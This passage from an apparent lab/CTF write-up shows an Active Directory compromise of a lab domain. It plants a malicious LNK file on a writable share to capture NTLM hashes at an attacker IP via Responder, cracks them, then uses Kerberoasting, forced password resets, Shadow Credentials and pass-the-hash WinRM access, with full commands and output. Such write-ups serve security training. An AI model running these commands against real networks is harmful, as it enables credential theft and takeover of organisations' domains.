| SHA-256: a91b 9c34 70b5 71dd bb7e 229d 6f9f 017f b3de d13a ecda 10a3 b587 3706 cde2 1a21
| -----BEGIN CERTIFICATE-----
| MIIC5jCCAc6gAwIBAgIQFfcMYcbksYNGcDlxPa+lezANBgkqhkiG9w0BAQsFADAc
| MRowGAYDVQQDExFXUy1JVC5vcmlvbi5sb2NhbDAeFw0yNjEwMDIxNTQ1MzVaFw0y
| NzA0MDMxNTQ1MzVaMBwxGjAYBgNVBAMTEVdTLUlULm9yaW9uLmxvY2FsMIIBIjAN
| BgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAwbXMreSEsH7wSWYfyXpG8WtqdRRe
| qBHxzKJsRFH6na016vkfwmmx3/klu/31UTzo0rG30uOyXzd3YrxFuzC6YMzXHnBx
| DZpc1BJjz2Y26r1jA5xeja8cN3gzq368ywBUds2AFOf664AMRCPi0aUZOttlykhm
| Mq13e/xOQq74aJPHtky4e60fafgVN7Efr3JvUzyq8o00ks61PzBpBeOE10yMp0fq
| RJ9VVjkyBD7cVKJ4evaEJ7OEDVFZjwvJ4qhFmlG3fwZlrNDURRrW5IFONAtgUmvj
| xZbQHvZzS3aq10XEZslNEjnniVbENg910ZqiuU920mbqKd9EbIaAJBrYKQIDAQAB
| oyQwIjATBgNVHSUEDDAKBggrBgEFBQcDATALBgNVHQ8EBAMCBDAwDQYJKoZIhvcN
| AQELBQADggEBAD3lCqIt0mJPDJdCIFDkedJYCG7jJy9uDKS3lUkAs4LkoMvD+JzQ
| HCikDcZryM+59VbtLtVjWFmgPv6ZnqvkdjIGcE2xiRl3HAIJM3TObGu491Y+UR0f
| 74sduW02wdkVzpABK2iRSFhSZvtnroI2iUnnV0p7JiDbj5pbO7ZiDXgfBXCK05Tz
| xev93Uesy5KJoVVkDoAZoeuF5yD7dAcb65b6dhHHBmf+Elt57yYaSnH3bVbYeFzI
| OCOy97Ou67xNsaeMzutXg7bmGjj4roglG5C7ajpB0e5nt40IkDjSIITbUVfOq8aY
| TWZUXHHcmh36PxSWRAA5wjAZlom2BYXdg1o=
|_-----END CERTIFICATE-----
5985/tcp  open  http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49668/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49669/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3389-TCP:V=7.99%I=7%D=12/19%Time=6B268923%P=x86_64-pc-linux-gnu%r(T
SF:erminalServerCookie,13,"\x03\0\0\x13\x0e\xd0\0\0\x124\0\x02\?\x08\0\x02
SF:\0\0\0");
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
```

</details>

The workstation has far less ports, but SMB is still available. We will take a look at it as well.

---

### SMB Enumeration

Because we have no credentials, we will start by using `nxc smb` with the `guest` account to see if we can enumerate the SMB shares (`—shares`). 

Note that the `hosts.txt` contains the hostnames of DC and WS.

```bash
└─$ nxc smb hosts.txt -u 'guest' -p '' --shares
SMB           10.0.0.5        445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:orion.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB           10.0.0.6        445    WS-IT            [*] Windows 11 / Server 2025 Build 26100 x64 (name:WS-IT) (domain:orion.local) (signing:True) (SMBv1:False)
SMB           10.0.0.5        445    DC01             [-] orion.local\guest: STATUS_ACCOUNT_DISABLED 
SMB           10.0.0.6        445    WS-IT            [+] orion.local\guest: 
SMB           10.0.0.6        445    WS-IT            [*] Enumerated shares
SMB           10.0.0.6        445    WS-IT            Share           Permissions     Type       Remark
SMB           10.0.0.6        445    WS-IT            -----           -----------     ----       ------
SMB           10.0.0.6        445    WS-IT            ADMIN$                          DISKTREE   Remote Admin
SMB           10.0.0.6        445    WS-IT            C$                              DISKTREE   Default share
SMB           10.0.0.6        445    WS-IT            Company                         DISKTREE   Company documents - all staff
SMB           10.0.0.6        445    WS-IT            IPC$            READ            IPC        Remote IPC
SMB           10.0.0.6        445    WS-IT            IT                              DISKTREE   IT admins only
SMB           10.0.0.6        445    WS-IT            Uploads         READ,WRITE      DISKTREE   Public Upload Share
Running nxc against 2 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```

We can see that the guest account is disabled in the DC but not in the WS, so we can find out the WS SMB shares.

We found that we have read and write permissions on the `Uploads` share.

Before reading the share, I also enumerate the valid users using `--rid-brute`.

```bash
└─$ nxc smb 'WS-IT.orion.local' -u 'guest' -p '' --rid-brute
SMB           10.0.0.6        445    WS-IT            [*] Windows 11 / Server 2025 Build 26100 x64 (name:WS-IT) (domain:orion.local) (signing:True) (SMBv1:False)
SMB           10.0.0.6        445    WS-IT            [+] orion.local\guest: 
SMB           10.0.0.6        445    WS-IT            500: WS-IT\Administrator (SidTypeUser)
SMB           10.0.0.6        445    WS-IT            501: WS-IT\Guest (SidTypeUser)
SMB           10.0.0.6        445    WS-IT            503: WS-IT\DefaultAccount (SidTypeUser)
SMB           10.0.0.6        445    WS-IT            504: WS-IT\WDAGUtilityAccount (SidTypeUser)
SMB           10.0.0.6        445    WS-IT            513: WS-IT\None (SidTypeGroup)
```

Apparently, WS only has built-in users.

Back to the `Uploads` share, we will read the available files with SMBMap.

The flags are very similar, except for the `-H` flag, which specifies the host, and the -r flag, which recursively reads the share (`—share` in NXC SMB).

```bash
└─$ smbmap -H WS-IT.orion.local -u 'guest' -p '' -r Uploads

...                                                        
                                                                                                                             
[+] IP: 10.0.0.6:445    Name: WS-IT.orion.local         Status: Authenticated
        Disk                                                    Permissions     Comment
        ----                                                    -----------     -------
        ADMIN$                                                  NO ACCESS       Remote Admin
        C$                                                      NO ACCESS       Default share
        Company                                                 NO ACCESS       Company documents - all staff
        IPC$                                                    READ ONLY       Remote IPC
        IT                                                      NO ACCESS       IT admins only
        Uploads                                                 READ, WRITE     Public Upload Share
        ./Uploads
        dr--r--r--                0 Mon Dec 21 19:00:15 2026    .
        dr--r--r--                0 Sun Oct  4 03:59:18 2026    ..
        fr--r--r--              509 Sun Oct  4 00:24:40 2026    README.txt
[*] Closed 1 connections                                                         
```

We found there is a README.txt. Grab it!

To get the README file, include the `-A` flag to include the pattern. 

In this case, `README.txt` will do.

```bash
└─$ smbmap -H WS-IT.orion.local -u guest -p '' -r Uploads -A 'README.txt'

...

[*] Detected 1 hosts serving SMB                                                                                                  
[*] Established 1 SMB connections(s) and 1 authenticated session(s)                                                          
[*] Performing file name pattern match!                                                                                      
[+] Match found! Downloading: Uploads//README.txt                                                                            
[+] Starting download: Uploads\README.txt (509 bytes)                                                                       
[+] File output to: /home/kali/Security-Labs/Hack Smarter/Active Directory/assets/images/Orion_Corp/Source/Loots/Uploads/10.0.0.6-Uploads_README.txt
[*] Closed 1 connections
```

Here is the file content.

```markdown
Orion Corp - Public Upload Share
=================================

This share is provided for staff to drop files for the IT department
(scanned documents, logs, screenshots, driver files, etc.).

GUIDELINES
----------
- Files placed here are collected and processed by IT daily.
- Do NOT store sensitive or personal data in this folder.
- Files older than 30 days are automatically removed.
- For urgent requests, contact the helpdesk: helpdesk@orion.local

Thank you,
Orion Corp IT Operations
```

It seems that the uploaded files will be handled by IT, we can take advantage of that.

With a writable share, we can try uploading a malicious LNK file that will force users to authenticate to us (via NTLM hashes) when they open the share.

---

## Compromising `b.williams` (LNK File Abuse in the `Uploads` Share)

To understand this attack, we can refer to [MITRE Forced Authentication Page](https://attack.mitre.org/techniques/T1187/), we know that SMB will try send credentials in order get a SMB resource.

> The Server Message Block (SMB) protocol is commonly used in Windows networks for authentication and communication between systems for access to resources and file sharing. When a Windows system attempts to connect to an SMB resource it **will automatically attempt to authenticate** and send **credential information** for the current user to the remote system. This behavior is typical in enterprise environments so that users do not need to enter credentials to access network resources.
> 

It is also easy to pull off this attack.

> A modified **.LNK** or .SCF file with the icon filename pointing to an external reference such as `\[remote address]\pic.png` that will force the system to load the resource when the icon is rendered to repeatedly gather credentials.
> 

To begin, we can use the `slinky` module (with `-M` flag) in NXC SMB, and fill out the required options (`-o` flag), including:

- `SERVER`: The included IP address in the LNK file. We will be using our IP address so that we can receive the hash.
- `NAME`: Name of the LNK file. I will just name it `slinky`.
- `SHARES`: The SMB share we want the LNK to write on, which is `Uploads`.

With this, we can write the LNK file to the `Uploads` share.

```bash
└─$ nxc smb 'WS-IT.orion.local' -u 'guest' -p '' -M slinky -o SERVER=192.168.211.2 NAME=slinky SHARES=Uploads
SMB           10.0.0.6        445    WS-IT            [*] Windows 11 / Server 2025 Build 26100 x64 (name:WS-IT) (domain:orion.local) (signing:True) (SMBv1:False)
SMB           10.0.0.6        445    WS-IT            [+] orion.local\guest:
SMB           10.0.0.6        445    WS-IT            [*] Enumerated shares
SMB           10.0.0.6        445    WS-IT            Share           Permissions     Type       Remark
SMB           10.0.0.6        445    WS-IT            -----           -----------     ----       ------
SMB           10.0.0.6        445    WS-IT            ADMIN$                          DISKTREE   Remote Admin
SMB           10.0.0.6        445    WS-IT            C$                              DISKTREE   Default share
SMB           10.0.0.6        445    WS-IT            Company                         DISKTREE   Company documents - all staff
SMB           10.0.0.6        445    WS-IT            IPC$            READ            IPC        Remote IPC
SMB           10.0.0.6        445    WS-IT            IT                              DISKTREE   IT admins only
SMB           10.0.0.6        445    WS-IT            Uploads         READ,WRITE      DISKTREE   Public Upload Share
SLINKY        10.0.0.6        445    WS-IT            [+] Found writable share: Uploads
SLINKY        10.0.0.6        445    WS-IT            [+] Created LNK file on the Uploads share
```

We can then set up our listener using Responder. The IP address comes from the `tun0` interface, so include it using the `-I` flag.

```bash
└─$ sudo responder -I tun0

...

[+] Listening for events...                                                                                                                                                                  

[SMB] NTLMv2-SSP Client   : 10.0.0.6
[SMB] NTLMv2-SSP Username : ORION\b.williams
[SMB] NTLMv2-SSP Hash     : b.williams::ORION:xxxxxxxxxxxx...
```

After a while, we can find the hash of `b.williams`.

> With access to the credential hash, an adversary can perform off-line Brute Force cracking to gain access to plaintext credentials.
> 

To do that, all we need is John the Ripper and the renowned `rockyou.txt`.

```bash
└─$ john b.williams.hash --wordlist=/usr/share/wordlists/rockyou.txt                                                                                                                        
Using default input encoding: UTF-8
Loaded 1 password hash (netntlmv2, NTLMv2 C/R [MD4 HMAC-MD5 32/64])
Will run 8 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
xxxxxxxxxxx      (b.williams)     
1g 0:00:00:00 DONE (2026-12-19 22:12) 3.571g/s 1038Kp/s 1038Kc/s 1038KC/s 100328..temyong
Use the "--show --format=netntlmv2" options to display all of the cracked passwords reliably
Session completed. 
```

With this, the `b.williams` account is now in our possession.

```bash
└─$ nxc smb WS-IT.orion.local -u 'b.williams' -p 'xxxxxxxxxxx' --shares
SMB           10.0.0.6        445    WS-IT            [*] Windows 11 / Server 2025 Build 26100 x64 (name:WS-IT) (domain:orion.local) (signing:True) (SMBv1:False)
SMB           10.0.0.6        445    WS-IT            [+] orion.local\b.williams:xxxxxxxxxxx 
SMB           10.0.0.6        445    WS-IT            [*] Enumerated shares
SMB           10.0.0.6        445    WS-IT            Share           Permissions     Type       Remark
SMB           10.0.0.6        445    WS-IT            -----           -----------     ----       ------
SMB           10.0.0.6        445    WS-IT            ADMIN$                          DISKTREE   Remote Admin
SMB           10.0.0.6        445    WS-IT            C$                              DISKTREE   Default share
SMB           10.0.0.6        445    WS-IT            Company         READ            DISKTREE   Company documents - all staff
SMB           10.0.0.6        445    WS-IT            IPC$            READ            IPC        Remote IPC
SMB           10.0.0.6        445    WS-IT            IT                              DISKTREE   IT admins only
SMB           10.0.0.6        445    WS-IT            Uploads         READ,WRITE      DISKTREE   Public Upload Share
```

We still don’t have access to the IT share, so we will be collecting the BloodHound loots.

{: .prompt-tip }
> During my initial attempt, I could not read the Company share.
> 
> 
> ```bash
> └─$ smbclient //WS-IT.orion.local/Company -U 'b.williams%xxxxxxxxxxx'                                                                                                            
> Try "help" to get a list of possible commands.
> smb: \> ls
> NT_STATUS_ACCESS_DENIED listing \*
> ```
> 
> The reason is that I did not specify the domain :(. It works when I include it before the username.
> 
> ```bash
> └─$ smbclient //WS-IT.orion.local/Company -U 'orion.local/b.williams%xxxxxxxxxxx'                                                                                                            
> Try "help" to get a list of possible commands.
> smb: \> ls
>   .                                   D        0  Sun Oct  4 04:10:44 2026
>   ..                                  D        0  Sun Oct  4 03:59:18 2026
>   Holiday_Schedule_2026.pdf           A     3303  Sun Oct  4 04:00:19 2026
>   Orion_Corp_Company_Profile.pdf      A  1133880  Sun Oct  4 04:11:06 2026
>   Shipping_Rates_2026.pdf             A     3422  Sun Oct  4 04:00:42 2026
> 
>                 20839419 blocks of size 4096. 14544101 blocks available
> ```
> 
> Lucky for me this time, the share is a rabbit hole.


---

## BloodHound

To collect the loots with NXC LDAP, include the `--bloodhound` and `--collection All` flags to collect all the loots. Don’t forget the DNS server using the `--dns-server` flag.

```bash
└─$ nxc ldap DC01.orion.local -u b.williams -p 'xxxxxxxxxxx' --bloodhound --collection All --dns-server 10.0.0.5
LDAP          10.0.0.5        389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:orion.local) (signing:Enforced) (channel binding:When Supported) 
LDAP          10.0.0.5        389    DC01             [+] orion.local\b.williams:xxxxxxxxxxx 
LDAP          10.0.0.5        389    DC01             Resolved collection methods: acl, adcs, container, dcom, group, localadmin, loggedon, objectprops, psremote, rdp, session, trusts
LDAP          10.0.0.5        389    DC01             Excluded collection methods: 
LDAP          10.0.0.5        389    DC01             Bloodhound data collection completed in 0M 58S
LDAP          10.0.0.5        389    DC01             Collecting ADCS data (CertiHound)...
LDAP          10.0.0.5        389    DC01             Found 34 certificate templates
LDAP          10.0.0.5        389    DC01             Found 1 Enterprise CAs
LDAP          10.0.0.5        389    DC01             Compressing output into /home/kali/.nxc/logs/DC01_10.0.0.5_2026-12-19_222302_bloodhound.zip
```

You can then launch BloodHound using `sudo bloodhound-cli up`.

After ingesting the ZIP file, we found that the `b.williams` account does not possess any useful outbound controls or groups.

![image.png](assets/images/Orion_Corp/image%201.png)

However, when we use the `All Kerberoastable users` query, we found the `svc-onboarding` account.

![image.png](assets/images/Orion_Corp/image%202.png)

With this finding, we can try to launch a Kerberoasting attack.

---

## Compromising `svc-onboarding` account (Kerberoasting)

In short, [Kerberoasting](https://hacktricks.wiki/en/windows-hardening/active-directory-methodology/kerberoast.html) works when the target account has a Service Principal Name (SPN).

> Kerberoasting focuses on the acquisition of TGS tickets, specifically those related to services operating under user accounts in Active Directory (AD), excluding computer accounts. The encryption of these tickets utilizes keys that originate from user passwords, allowing for offline credential cracking. The use of a user account as a service is indicated by a **non-empty ServicePrincipalName (SPN)** property.
> 

In our case, the `svc-onboarding` account has the SPN `HTTP/onboarding.orion.local`.

![image.png](assets/images/Orion_Corp/image%203.png)

Another requirement is we need to have a valid user account, which we have `b.williams`.

> Any authenticated domain user can request TGS tickets, so no special privileges are needed.
> 

With that, we can try to get the Ticket Grant Service (TGS).

```bash
└─$ nxc ldap DC01.orion.local -u 'b.williams' -p 'xxxxxxxxxxx' --kerberoast kerberoast_output --kerberoast-account svc-onboarding --dns-server 10.0.0.5
LDAP          10.0.0.5        389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:orion.local) (signing:Enforced) (channel binding:When Supported) 
LDAP          10.0.0.5        389    DC01             [+] orion.local\b.williams:xxxxxxxxxxx 
LDAP          10.0.0.5        389    DC01             [*] Total of records returned 1
LDAP          10.0.0.5        389    DC01             [*] sAMAccountName: svc-onboarding, memberOf: CN=Helpdesk Operators,OU=Orion,DC=orion,DC=local, pwdLastSet: 2026-10-07 03:30:28.048542, lastLogon: <never>
LDAP          10.0.0.5        389    DC01             $krb5tgs$23$*svc-onboarding$ORION.LOCAL$orion.local\svc-onboarding*$xxxxxxxxxxxxxxxxxxxxxxxxx.......
```
{: .prompt-tip }
> The flags can be very confusing some times:
- The `--kerberoast` flag specifies the file to store the result.
- While the `--kerberoast-account` specifies that it is a Kerberoasting (Not Targeted Kerberoasting) attack and which account we would like to launch the attack on.
> 

After obtaining the TGS, we can crack the password :).

```bash
└─$ john kerberoast_output --wordlist=/usr/share/wordlists/rockyou.txt                                                                                                                      
Using default input encoding: UTF-8
Loaded 1 password hash (krb5tgs, Kerberos 5 TGS etype 23 [MD4 HMAC-MD5 RC4])
Will run 8 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
xxxxxxxxxxx     (?)     
1g 0:00:00:01 DONE (2026-12-19 22:32) 0.7812g/s 1100Kp/s 1100Kc/s 1100KC/s patito4667983..parnparn
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
```

Now it’s time to see what the `svc-onboarding` account can do.

---

## Compromising `s.mitchell`, `d.brooks`, and `j.carter` (ForceChangePassword)

The `svc-onboarding` account is the sole member of HelpdeskOps. This gives `svc-onboarding` the `ForceChangePassword` permission on multiple accounts.

![image.png](assets/images/Orion_Corp/image%204.png)

As the name suggest, we can force the user to change their passwords. 

We can achieve it easily using `net rpc password`. We supply the target user and the password, then valid credentials (in the format of `<domain>/<user>%<password>`), and finally specify the Domain Controller using the `-S` flag.

```bash
└─$ net rpc password "s.mitchell" "VerySecureP@ssw0rd" -U "orion.local"/"svc-onboarding"%"xxxxxxxxxxx" -S "DC01.orion.local"
└─$ net rpc password "d.brooks" "VerySecureP@ssw0rd" -U "orion.local"/"svc-onboarding"%"xxxxxxxxxxx" -S "DC01.orion.local"                                                                
└─$ net rpc password "j.carter" "VerySecureP@ssw0rd" -U "orion.local"/"svc-onboarding"%"xxxxxxxxxxx" -S "DC01.orion.local"  
```

> These commands do not have outputs.
> 

I can now include all the users into the `fcp.txt` file, and then batch authenticate to the DC. 

 The `—continue-on-success` flag makes NXC continue down the list after a successful authentication.

```bash
└─$ nxc smb DC01.orion.local -u fcp.txt -p 'VerySecureP@ssw0rd' --continue-on-success
SMB           10.0.0.5        445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:orion.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB           10.0.0.5        445    DC01             [+] orion.local\s.mitchell:VerySecureP@ssw0rd 
SMB           10.0.0.5        445    DC01             [+] orion.local\d.brooks:VerySecureP@ssw0rd 
SMB           10.0.0.5        445    DC01             [+] orion.local\j.carter:VerySecureP@ssw0rd 
```

Now, 3 more accounts are compromised.

---

## Compromising `d.miller` and `m.white` (Shadow Credentials)

Among the freshly compromised accounts, `s.mitchell` has `GenericWrite` permissions on two new users.

![image.png](assets/images/Orion_Corp/image%205.png)

We can read the General section for more info on GenericWrite.

> Generic Write access grants you the ability to write to any non-protected attribute on the target object, including "members" for a group, and "serviceprincipalnames" for a user
> 

To utilize this, we can write SPNs to the new users, and then launch a Kerberoasting attack, namely Targeted Kerberoasting. However, we need to crack the passwords.

A better approach is the [Shadow Credentials](https://www.thehacker.recipes/ad/movement/kerberos/shadow-credentials) attack, it will try to overwrite the `msDS-KeyCredentialLink` attribute.

> Active Directory user and computer objects have an attribute called `msDS-KeyCredentialLink` where raw public keys can be set. When trying to pre-authenticate with PKINIT, the KDC will check that the authenticating user has knowledge of the **matching private key**, and a TGT will be sent if there is a match.
> 

Because we have GenericWrite, we can append our public key to users.

> This allows attackers to create a key pair, append to raw public key in the attribute, and obtain persistent and stealthy access to the target object (can be a user or a computer).
> 

To launch Shadow Credentials, we can use `certipy shadow`. The auto mode is powerful enough to find the right exploit and specify the target account using `-account`. Visit the help menu for more info.

We will start with `d.miller`.

```bash
└─$ certipy-ad shadow auto -u s.mitchell -p 'VerySecureP@ssw0rd' -dc-ip 10.0.0.5 -account d.miller
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Targeting user 'd.miller'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID '4b0befcf267349fd9afc881c0de560af'
[*] Adding Key Credential with device ID '4b0befcf267349fd9afc881c0de560af' to the Key Credentials for 'd.miller'
[*] Successfully added Key Credential with device ID '4b0befcf267349fd9afc881c0de560af' to the Key Credentials for 'd.miller'
[*] Authenticating as 'd.miller' with the certificate
[*] Certificate identities:
[*]     No identities found in this certificate
[*] Using principal: 'd.miller@orion.local'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'd.miller.ccache'
[*] Wrote credential cache to 'd.miller.ccache'
[*] Trying to retrieve NT hash for 'd.miller'
[*] Restoring the old Key Credentials for 'd.miller'
[*] Successfully restored the old Key Credentials for 'd.miller'
[*] NT hash for 'd.miller': xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
```

And `m.white` as well.

```bash
└─$ certipy-ad shadow auto -u s.mitchell -p 'VerySecureP@ssw0rd' -dc-ip 10.0.0.5  -account m.white
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Targeting user 'm.white'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID '3f23d0b3977345628fd70d510f0fdf61'
[*] Adding Key Credential with device ID '3f23d0b3977345628fd70d510f0fdf61' to the Key Credentials for 'm.white'
[*] Successfully added Key Credential with device ID '3f23d0b3977345628fd70d510f0fdf61' to the Key Credentials for 'm.white'
[*] Authenticating as 'm.white' with the certificate
[*] Certificate identities:
[*]     No identities found in this certificate
[*] Using principal: 'm.white@orion.local'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'm.white.ccache'
[*] Wrote credential cache to 'm.white.ccache'
[*] Trying to retrieve NT hash for 'm.white'
[*] Restoring the old Key Credentials for 'm.white'
[*] Successfully restored the old Key Credentials for 'm.white'
[*] NT hash for 'm.white': xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
```

With the NT hashes, we can authenticate ourselves using pass the hash.

---

## WinRM Access and User Flag

The `m.white` account is within the `WS-IT-RemoteAccess` group, which has WinRM access.

![image.png](assets/images/Orion_Corp/image%206.png)

So we can use `evil-winrm` to access to WS. We will be using `-H` to provide the hash.

```powershell
└─$ evil-winrm -i WS-IT.orion.local -u m.white -H xxxxxxxxxxxxxxxxxxxxxxxxxxxx
                                        
...

*Evil-WinRM* PS C:\Users\m.white\Documents> whoami /all

USER INFORMATION
----------------

User Name     SID
============= =============================================
orion\m.white S-1-5-21-285037524-3800758587-3641439792-1111

GROUP INFORMATION
-----------------

Group Name                             Type             SID                                           Attributes
====================================== ================ ============================================= ==================================================
Everyone                               Well-known group S-1-1-0                                       Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                          Alias            S-1-5-32-545                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users        Alias            S-1-5-32-580                                  Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                   Well-known group S-1-5-2                                       Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users       Well-known group S-1-5-11                                      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization         Well-known group S-1-5-15                                      Mandatory group, Enabled by default, Enabled group
ORION\WS-IT-RemoteAccess               Group            S-1-5-21-285037524-3800758587-3641439792-1110 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication       Well-known group S-1-5-64-10                                   Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level Label            S-1-16-8192

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled

USER CLAIMS INFORMATION
-----------------------

User claims unknown.

Kerberos support for Dynamic Access Control on this device has been disabled.
```

And the user flag is in the Desktop.

```powershell
*Evil-WinRM* PS C:\Users\m.white\Desktop> dir

    Directory: C:\Users\m.white\Desktop

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         10/3/2026   4:59 PM           4589 user.txt
```

:D

```bash

⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣠⣴⣾⣿⣿⣿⣿⣶⣶⣶⣤⣤⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣴⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣼⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣧⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣼⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠟⠛⠉⠀⠀⠀⠀⠀⠀⠀⠀⠈⠙⣿⣿⣿⣿⣿⣿⣿⣆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⣿⣿⣿⣿⣿⣿⣿⣿⣿⠟⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣀⣤⣿⣿⣿⣿⣿⣿⣿⣿⣧⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣦⡄⠀⠀⠀⠀⠀⠀⠀⠀⣀⣴⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⣿⣿⣿⣿⣿⠿⠿⠿⠿⣿⣦⣄⠀⠀⠀⠀⠀⢼⣿⣿⡿⠋⠉⠀⠈⢙⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣾⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠈⠙⠛⠁⠀⠀⠀⢀⣼⠟⠋⠀⠀⠀⠀⢀⣼⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⣿⣿⣿⣿⣿⣷⣶⣾⣿⣿⣷⣶⣄⠀⠀⠀⠀⠸⠃⣠⣴⣶⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⣿⣿⣿⣿⣿⠿⢿⣿⣿⣿⣿⣿⡿⠀⠀⠀⠀⠀⠀⠻⠿⣿⣿⣿⠿⠟⠋⠉⢻⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⣿⣿⣿⣿⠁⠀⠀⠈⠉⠉⠉⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣸⣿⣿⣿⣿⣿⣿⣷⠀⠀⠀⠀⠀⠀⠀⠀⠀
